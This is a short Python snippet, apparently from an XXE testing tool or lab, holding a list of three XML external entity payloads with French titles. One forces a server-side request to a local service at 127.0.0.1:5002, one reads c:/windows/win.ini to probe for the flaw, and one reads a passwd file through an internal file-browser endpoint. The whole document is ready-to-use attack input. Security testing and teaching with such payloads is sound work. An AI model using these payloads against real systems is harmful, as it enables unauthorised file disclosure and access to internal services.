XXE_PAYLOADS = [
   
    {
        "title": "📂 Réaliser une SSRF interne",
        "description": "Payload pour faire une requête HTTP interne (serveur local)",
        "xml": """<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "http://127.0.0.1:5002/secret">
]>
<root>
    <check>&xxe;</check>
</root>"""
    },
    {
        "title": "🧪 Test de fuite d’information",
        "description": "Exemple simple pour voir si l'application est vulnérable",
        "xml": """<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<root>
    <test>&xxe;</test>
</root>"""
    },
    {
    "title": "📁 Vol d'un fichier interne (File Browser)",
    "description": "Lit un fichier arbitraire via le File Browser interne (ex: etc/passwd.txt)",
    "xml": """<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "http://127.0.0.1:5002/file?path=etc/passwd.txt">
]>
<root>
    <file>&xxe;</file>
</root>"""
}

]
